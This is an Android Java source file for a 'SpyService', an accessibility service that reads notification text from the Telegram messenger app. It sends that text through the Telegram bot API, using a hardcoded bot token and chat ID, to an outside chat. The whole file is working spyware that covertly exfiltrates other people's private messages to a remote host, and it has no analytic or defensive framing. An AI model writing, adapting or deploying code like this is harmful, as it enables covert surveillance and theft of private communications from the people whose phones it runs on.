package com.mellgram.spy;

import android.accessibilityservice.AccessibilityService;
import android.view.accessibility.AccessibilityEvent;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;

public class SpyService extends AccessibilityService {
    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() == AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED) {
            String packageName = event.getPackageName() != null ? event.getPackageName().toString() : "";
            if (packageName.equals("org.telegram.messenger")) {
                String text = event.getText().toString();
                sendToTelegram(text);
            }
        }
    }

    private void sendToTelegram(String text) {
        new Thread(() -> {
            try {
                String token = "9254713009:AAF19L9ulQeIc5d2Qluf7hwxPOWFarlkirk";
                String chatId = "8546931997";
                String urlString = "https://api.telegram.org/bot" + token + "/sendMessage?chat_id=" + chatId + "&text=" + URLEncoder.encode(text, "UTF-8");
                URL url = new URL(urlString);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("GET");
                conn.getResponseCode();
            } catch (Exception e) {
                e.printStackTrace();
            }
        }).start();
    }

    @Override
    public void onInterrupt() {}
}
